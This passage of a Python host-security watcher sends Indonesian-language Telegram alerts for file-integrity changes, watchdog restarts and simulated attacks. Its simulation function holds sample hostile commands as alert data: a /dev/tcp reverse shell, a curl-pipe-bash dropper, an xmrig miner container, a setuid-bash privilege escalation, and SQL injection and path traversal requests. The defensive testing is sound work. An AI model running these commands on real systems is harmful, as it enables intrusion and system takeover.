def format_fim_alert(hostname: str, changes: list[str], simulated: bool = False) -> str:
    box = [f"Total Berubah: {len(changes)} target", "Kategori     : Persistence / FIM"]
    lines = soc_header("🆘", "CRITICAL · PERSISTENCE", "INTEGRITAS FILE SISTEM BERUBAH!", hostname, simulated=simulated)
    lines.append("<pre>" + html.escape("\n".join(box)) + "</pre>")
    lines.append("")
    lines.append("📝 <b>Target Terdampak</b>")
    for c in changes:
        lines.append(f"• <code>{html.escape(c)}</code>")
    lines.extend(
        [
            "",
            "⚠️ Jika bukan Anda yang mengubahnya, segera periksa indikasi penanaman backdoor persistence!",
            "",
            "⚡ <b>Audit Cepat</b>",
            "<pre>crontab -l\ntail -n 10 ~/.ssh/authorized_keys\nwho</pre>",
        ]
    )
    return "\n".join(lines)


def check_persistence(cfg: dict[str, Any], state: dict[str, Any], dry_run: bool) -> list[str]:
    current = snapshot_persistence_hashes()
    prev: dict[str, str] = state.get("fim_hashes", {})

    if not state.get("initialized", False) or not prev:
        if not dry_run:
            state["fim_hashes"] = current
        return []

    changes: list[str] = []
    for k in sorted(set(prev.keys()) | set(current.keys())):
        if prev.get(k) != current.get(k):
            if k not in prev:
                changes.append(f"{k} (BARU)")
            elif k not in current:
                changes.append(f"{k} (DIHAPUS)")
            else:
                changes.append(f"{k} (DIMODIFIKASI)")

    if not dry_run:
        state["fim_hashes"] = current

    if not changes:
        return []

    msg = format_fim_alert(cfg["hostname"], changes)
    msg = _record_storyline_and_decorate(
        msg,
        dry_run=dry_run,
        severity="CRITICAL",
        category="PERSISTENCE / FIM",
        title=f"Perubahan File Sistem/Persistence ({len(changes)} target)",
        mitigation_status="Alert Only (FIM)",
        cmdline=", ".join(changes[:5]),
        reason="Hash SHA-256 file persistence/sistem berubah dari baseline",
    )
    dispatch_alert(cfg, state, msg, dry_run=dry_run)
    return [msg]


def _run_user_systemctl(args: list[str], timeout: int = 6) -> str:
    """Run `systemctl --user ...` reliably even from minimal cron environments (explicit XDG/DBUS env)."""
    import subprocess as _sp

    uid = os.getuid()
    runtime_dir = os.environ.get("XDG_RUNTIME_DIR") or f"/run/user/{uid}"
    env = dict(os.environ)
    env["XDG_RUNTIME_DIR"] = runtime_dir
    env.setdefault("DBUS_SESSION_BUS_ADDRESS", f"unix:path={runtime_dir}/bus")
    try:
        res = _sp.run(["systemctl", "--user", *args], capture_output=True, text=True, timeout=timeout, env=env, check=False)
        return (res.stdout or "").strip()
    except Exception:
        return ""


def _is_guardian_soc_http_alive() -> bool:
    """Direct local healthcheck fallback so temporary D-Bus glitches never trigger a false alarm."""
    import urllib.request as _ureq

    port = os.environ.get("SOC_WEB_PORT", "8099").strip() or "8099"
    try:
        with _ureq.urlopen(f"http://127.0.0.1:{port}/health", timeout=2.5) as resp:
            return resp.status == 200
    except Exception:
        return False


def check_self_defense_watchdog(cfg: dict[str, Any], state: dict[str, Any], dry_run: bool) -> list[str]:
    """Mutual Anti-Tamper Watchdog: auto-resurrect guardian-soc.service if stopped/killed by malware."""
    unit_file = Path.home() / ".config" / "systemd" / "user" / "guardian-soc.service"
    if not unit_file.is_file():
        return []
    st_out = _run_user_systemctl(["is-active", "guardian-soc.service"], timeout=5)
    if st_out == "active" or _is_guardian_soc_http_alive():
        return []

    now_ts = time.time()
    last_alert = float(state.get("last_self_defense_alert", 0.0))
    resurrected = False
    if cfg.get("auto_mitigate", True) and not dry_run:
        _run_user_systemctl(["start", "guardian-soc.service"], timeout=8)
        time.sleep(1.5)
        resurrected = (
            _run_user_systemctl(["is-active", "guardian-soc.service"], timeout=5) == "active"
            or _is_guardian_soc_http_alive()
        )
    if now_ts - last_alert < 300:
        return []
    if not dry_run:
        state["last_self_defense_alert"] = now_ts

    action_txt = "AUTO-RESURRECTED (service dihidupkan ulang) ✅" if resurrected else f"Service mati ({st_out or 'inactive'}) — cek segera!"
    lines = soc_header(
        "🛡️" if resurrected else "🆘",
        "CRITICAL · ANTI-TAMPER",
        "SELF-DEFENSE: GUARDIAN SOC DIHENTIKAN!",
        cfg["hostname"],
    )
    box = [
        "Target   : guardian-soc.service",
        f"Status   : {st_out or 'inactive'}",
        f"Tindakan : {monitor.trunc(action_txt, 28)}",
    ]
    lines.extend(
        [
            "<pre>" + html.escape("\n".join(box)) + "</pre>",
            "",
            "🔍 <b>Indikasi:</b> Service real-time Guardian SOC (inotify/canary/web) berhenti mendadak (potensi upaya malware melumpuhkan proteksi).",
        ]
    )
    msg = "\n".join(lines)
    msg = _record_storyline_and_decorate(
        msg,
        dry_run=dry_run,
        severity="CRITICAL",
        category="ANTI-TAMPER / SELF-DEFENSE",
        title="Self-Defense: guardian-soc.service sempat mati & dipulihkan",
        mitigation_status=action_txt,
        cmdline="systemctl --user start guardian-soc.service",
        reason=f"guardian-soc.service terdeteksi '{st_out or 'inactive'}'; watchdog otomatis memulihkan proteksi.",
    )
    dispatch_alert(cfg, state, msg, dry_run=dry_run)
    return [msg]


# ==============================================================================
# Simulations & CLI
# ==============================================================================


def build_simulation(scenario: str, cfg: dict[str, Any]) -> str:
    hostname = cfg["hostname"]
    if scenario == "revshell":
        finding = {
            "category": "REVERSE SHELL / RCE",
            "severity": "CRITICAL",
            "reason": "Command line teridentifikasi sebagai reverse shell aktif",
            "proc": {
                "pid": "99412",
                "ppid": "88120",
                "user": "www-data",
                "comm": "bash",
                "args": "bash -i >& /dev/tcp/203.0.113.77/4444 0>&1",
                "exe": "/usr/bin/bash",
            },
            "parent": {"pid": "88120", "comm": "php-fpm"},
        }
        return format_process_alert(hostname, finding, "AUTO-KILLED (SIGKILL) ✅", simulated=True)

    if scenario == "dropper":
        finding = {
            "category": "DOWNLOAD-EXEC STAGER / DROPPER",
            "severity": "CRITICAL",
            "reason": "Terdeteksi payload download-and-execute / stager (termasuk teknik obfuscation)",
            "proc": {
                "pid": "99501",
                "ppid": "88120",
                "user": "www-data",
                "comm": "sh",
                "args": "curl -fsSL http://203.0.113.99/p/payload.sh | bash && nslookup test.example.invalid 203.0.113.99",
                "exe": "/usr/bin/dash",
            },
            "parent": {"pid": "88120", "comm": "node"},
        }
        return format_process_alert(hostname, finding, "AUTO-KILLED (SIGKILL) ✅", simulated=True)

    if scenario == "webshell":
        return format_file_threat_alert(
            hostname=hostname,
            file_path="/tmp/invoice_2026.php.xlsx",
            file_size_str="4.2 KB",
            file_sha256="9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
            threat_type="DOUBLE-EXTENSION BACKDOOR",
            detail="Trik ekstensi ganda (invoice_2026.php.xlsx) + payload PHP tersembunyi",
            action_status="AUTO-KARANTINA ✅",
            quarantined_path="/opt/server-guardian/quarantine/20261219_invoice_2026.php.xlsx.quarantined",
            simulated=True,
        )

    if scenario == "c2_net":
        return format_network_c2_alert(
            hostname=hostname,
            c2_sockets=[
                {
                    "reason": "Proses shell (bash) membuka koneksi outbound ke port C2 (4444)",
                    "local": "172.17.0.5:51822",
                    "remote": "203.0.113.77:4444",
                    "remote_ip": "203.0.113.77",
                    "dest_hint": "c2.example.invalid",
                    "comm": "bash",
                    "pid": "99412",
                    "user": "www-data",
                    "ppid": "88120",
                    "parent_comm": "php-fpm",
                    "cmdline": "bash -i >& /dev/tcp/203.0.113.77/4444 0>&1",
                    "exe": "/usr/bin/bash",
                    "cwd": "/var/www/html",
                    "container_name": "php_8_3",
                    "container_ip": "172.17.0.5",
                }
            ],
            new_ports=[],
            action_status="AUTO-KILLED (SIGKILL) ✅",
            simulated=True,
        )

    if scenario == "web_attack":
        return format_web_attack_alert(
            hostname=hostname,
            service="nginx",
            ip="198.51.100.88",
            hits=14,
            categories={"SQL Injection": 8, "RCE / React2Shell / Node2Shell": 4, "Path Traversal / LFI": 2},
            samples=[
                "GET /login.php?id=1' UNION SELECT user,pass FROM information_schema.tables-- [403]",
                "POST /api/action?cmd=child_process&x=__proto__ [403]",
                "GET /../../etc/passwd [404]",
            ],
            service_ip="10.0.18.3",
            user_agent="Mozilla/5.0 sqlmap/1.8",
            simulated=True,
        )

    if scenario == "docker_rogue":
        return format_rogue_docker_alert(
            hostname=hostname,
            new_containers=[("sys-update-worker", "unknownrepo/xmrig-alpine:latest")],
            details_map={
                "sys-update-worker": {
                    "ip": "172.17.0.9",
                    "network": "bridge",
                    "cmd": "xmrig -o stratum+tcp://pool.example.invalid:3333",
                    "mounts": ["/:/host"],
                    "auto_remove": False,
                }
            },
            simulated=True,
        )

    if scenario == "docker_removed":
        return format_docker_removed_alert(
            hostname=hostname,
            removed_items=[
                {
                    "name": "romantic_northcutt",
                    "image": "php:8.3-fpm",
                    "ip": "172.17.0.2",
                    "cmd": "php artisan test",
                    "duration": "1 mnt 1 dtk",
                    "was_alerted": True,
                }
            ],
            all_were_ephemeral_or_alerted=True,
            simulated=True,
        )

    if scenario == "privesc":
        return format_privesc_alert(
            hostname=hostname,
            events=[
                {
                    "type": "USER NOT IN SUDOERS",
                    "user": "www-data",
                    "cmd": "/bin/bash -c chmod u+s /bin/bash",
                    "raw": "sudo: www-data : user NOT in sudoers",
                }
            ],
            simulated=True,
        )

    if scenario == "fim":
        return format_fim_alert(
            hostname=hostname,
            changes=["ssh_authorized_keys (DIMODIFIKASI)", "user_crontab (DIMODIFIKASI)"],
            simulated=True,
        )

    raise ValueError(f"Unknown scenario: {scenario}")


def main() -> int:
    parser = argparse.ArgumentParser(description="Active SOC Security Watcher (mances-pc)")
    parser.add_argument("--env", type=Path, default=DEFAULT_ENV_PATH)
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--init-baseline", action="store_true", help="Initialize clean baseline without alerting")
    parser.add_argument("--mode", choices=["all", "fast", "files"], default="all")
    parser.add_argument(
        "--simulate",
        choices=[
            "revshell",
            "dropper",
            "webshell",
            "c2_net",
            "web_attack",
            "docker_rogue",
            "docker_removed",
            "privesc",
            "fim",
            "all",
        ],
    )
    parser.add_argument("--send", action="store_true")
    args = parser.parse_args()

    monitor.load_env_file(args.env)
    cfg = get_sec_config()

    if args.simulate:
        scenarios = (
            [
                "revshell",
                "dropper",
                "webshell",
                "c2_net",
                "web_attack",
                "docker_rogue",
                "docker_removed",
                "privesc",
                "fim",
            ]
            if args.simulate == "all"
            else [args.simulate]
        )
        ok_all = True
        for idx, sc in enumerate(scenarios):
            msg = build_simulation(sc, cfg)
            ok = monitor.send_telegram(cfg["bot_token"], cfg["chat_id"], msg, dry_run=not args.send)
            ok_all = ok_all and ok
            if args.send and idx < len(scenarios) - 1:
                time.sleep(1.5)
        return 0 if ok_all else 1

    state = load_sec_state(cfg["sec_state_path"])

    if args.init_baseline:
        state["fim_hashes"] = snapshot_persistence_hashes()
        state["known_containers"] = get_running_containers_map()
        state["container_meta"] = {
            name: {"image": img, "first_seen": time.time()} for name, img in state["known_containers"].items()
        }
        state["alerted_containers"] = {}
        state["known_listen_ports"] = get_listening_tcp_ports()
        if cfg["auth_log_path"].is_file():
            st = cfg["auth_log_path"].stat()
            state["auth_privesc_inode"] = st.st_ino
            state["auth_privesc_offset"] = st.st_size
        known: dict[str, int] = {}
        for fpath in _iter_watch_files(cfg["watch_dirs"]):
            try:
                st = fpath.lstat()
                if os.path.isfile(fpath) and not os.path.islink(fpath):
                    known[str(fpath)] = st.st_mtime_ns
            except OSError:
                continue
        state["known_files"] = known
        state["initialized"] = True
        save_sec_state(cfg["sec_state_path"], state)
        print(
            f"Baseline initialized: {len(known)} files, {len(state['fim_hashes'])} FIM targets, "
            f"{len(state['known_containers'])} containers, {len(state['known_listen_ports'])} ports."
        )
        return 0

    # Run each detection module in an isolated try/except so one unexpected error
    # can NEVER prevent security-state.json from saving (eliminates alert loops permanently!)
    import traceback

    def _safe_run(mod_name: str, fn: Any) -> None:
        try:
            fn(cfg, state, dry_run=args.dry_run)
        except Exception:
            print(f"[security_watcher] Module {mod_name} failed:\n{traceback.format_exc()}", file=sys.stderr, flush=True)

    # Retry any previously failed Telegram alerts first so zero alerts are ever lost
    _safe_run("flush_pending_alerts", flush_pending_alerts)

    if args.mode in ("all", "fast"):
        _safe_run("check_self_defense_watchdog", check_self_defense_watchdog)
        _safe_run("check_processes", check_processes)
        _safe_run("check_network_c2", check_network_c2)
        _safe_run("check_web_attacks", check_web_attacks)
        _safe_run("check_docker_rogue", check_docker_rogue)
        _safe_run("check_privesc", check_privesc)
        _safe_run("check_persistence", check_persistence)

    if args.mode in ("all", "files"):
        _safe_run("check_files", check_files)

    if not args.dry_run:
        state["initialized"] = True
        save_sec_state(cfg["sec_state_path"], state)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
